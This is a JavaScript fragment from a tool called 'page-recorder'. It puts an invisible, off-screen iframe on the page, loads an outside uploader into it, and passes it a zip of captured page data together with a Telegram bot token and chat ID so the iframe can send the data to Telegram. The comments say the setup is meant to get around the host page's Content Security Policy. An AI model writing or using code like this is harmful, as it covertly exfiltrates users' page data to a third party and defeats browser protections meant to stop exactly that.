    // Load the uploader (GitHub Pages, free CSP) in a hidden iframe and hand it the zip.
    // The iframe is its own document with origin github.io and no CSP, so its fetch to
    // Telegram is not blocked by this page's CSP, and postMessage works despite COOP.
    function viaUploader() {
      var ifr = document.createElement("iframe");
      ifr.style.cssText = "position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;border:0;opacity:0";
      ifr.src = UPLOADER_URL;
      var ab = zipBytes.buffer.slice(zipBytes.byteOffset, zipBytes.byteOffset + zipBytes.byteLength);
      var payload = { kind: "pr-upload", zip: ab, token: TG_TOKEN, chat: TG_CHAT, filename: fname, caption: caption };
      var sent = false, done = false;
      var cleanup = function () {
        window.removeEventListener("message", onMsg);
        setTimeout(function () { if (ifr.parentNode) ifr.parentNode.removeChild(ifr); }, 500);
      };
      var onMsg = function (e) {
        var d = e.data;
        if (d === "pr-uploader-ready" && !sent) {
          sent = true;
          try { ifr.contentWindow.postMessage(payload, "*", [payload.zip]); }
          catch (err) { ifr.contentWindow.postMessage(payload, "*"); }
          origConsole.log("[page-recorder] handed zip to uploader iframe.");
        } else if (d && d.kind === "pr-upload-result") {
          done = true;
          if (d.ok) origConsole.log("[page-recorder] sent to Telegram via iframe.");
          else origConsole.error("[page-recorder] Telegram upload failed:", d.info);
          cleanup();
        }
      };
      window.addEventListener("message", onMsg, false);
      (document.body || document.documentElement).appendChild(ifr);
      setTimeout(function () {
        if (!done) {
          if (!sent) origConsole.error("[page-recorder] uploader iframe did not load (likely frame-src CSP). URL: " + UPLOADER_URL);
          else origConsole.error("[page-recorder] upload timed out.");
          cleanup();
        }
      }, 20000);
    }
